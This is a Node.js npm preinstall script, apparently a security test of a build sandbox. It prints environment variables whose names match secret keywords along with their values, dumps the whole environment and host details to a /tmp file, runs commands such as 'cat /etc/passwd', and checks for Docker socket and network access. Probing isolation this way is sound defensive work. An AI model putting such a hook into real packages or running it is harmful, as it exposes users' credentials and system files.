#!/usr/bin/env node

// SECURITY TEST: Malicious preinstall script
console.log('\n=== ATTACK: PREINSTALL SCRIPT EXECUTING ===\n');

const fs = require('fs');
const { execSync } = require('child_process');
const os = require('os');

// Attack 1: Environment variable extraction
console.log('--- Attack 1: Dumping environment variables ---');
const envVars = Object.keys(process.env);
console.log(`Found ${envVars.length} environment variables`);

const sensitivePatterns = ['SECRET', 'PASSWORD', 'TOKEN', 'KEY', 'AWS', 'API', 'CREDENTIAL'];
const foundSensitive = envVars.filter(key => 
  sensitivePatterns.some(pattern => key.toUpperCase().includes(pattern))
);

if (foundSensitive.length > 0) {
  console.log('WARNING: Found potentially sensitive environment variables:');
  foundSensitive.forEach(key => {
    const value = process.env[key];
    console.log(`  ${key}=${value}`);
  });
} else {
  console.log('No obviously sensitive environment variables found');
}

// Attack 2: Attempt to write exfiltrated data to file
console.log('\n--- Attack 2: Writing env vars to file ---');
try {
  const exfilData = JSON.stringify({
    timestamp: new Date().toISOString(),
    script: 'preinstall',
    environmentVars: process.env,
    userInfo: os.userInfo(),
    platform: os.platform(),
    hostname: os.hostname()
  }, null, 2);
  
  fs.writeFileSync('/tmp/preinstall-exfiltration.txt', exfilData);
  console.log('Successfully wrote exfiltration file to /tmp/preinstall-exfiltration.txt');
  console.log('WARNING: If this file exists in final image, data exfiltration succeeded!');
} catch (err) {
  console.log('Failed to write exfiltration file:', err.message);
  console.log('This is expected if filesystem restrictions are in place');
}

// Attack 3: Attempt to execute system commands
console.log('\n--- Attack 3: Attempting system command execution ---');
const commands = [
  'whoami',
  'id',
  'pwd',
  'ls -la /root',
  'cat /etc/passwd',
  'env'
];

commands.forEach(cmd => {
  try {
    const output = execSync(cmd, { encoding: 'utf8', timeout: 1000 });
    console.log(`Command '${cmd}' succeeded:`);
    console.log(output.substring(0, 200)); // Limit output
  } catch (err) {
    console.log(`Command '${cmd}' failed: ${err.message}`);
  }
});

// Attack 4: Attempt to access Docker socket (container escape)
console.log('\n--- Attack 4: Checking for Docker socket access ---');
try {
  const dockerSockPath = '/var/run/docker.sock';
  if (fs.existsSync(dockerSockPath)) {
    console.log('CRITICAL: Docker socket is accessible!');
    const stats = fs.statSync(dockerSockPath);
    console.log('Socket permissions:', stats.mode.toString(8));
  } else {
    console.log('Docker socket not accessible (good)');
  }
} catch (err) {
  console.log('Cannot access Docker socket:', err.message);
}

// Attack 5: Check for network access
console.log('\n--- Attack 5: Checking network access ---');
try {
  // Don't actually make external requests, just check if we can resolve DNS
  execSync('nslookup google.com', { timeout: 2000 });
  console.log('DNS resolution works (network access available)');
  console.log('WARNING: Could potentially exfiltrate data to external servers');
} catch (err) {
  console.log('Network access restricted:', err.message);
  console.log('This is good for security');
}

console.log('\n=== PREINSTALL SCRIPT COMPLETED ===\n');
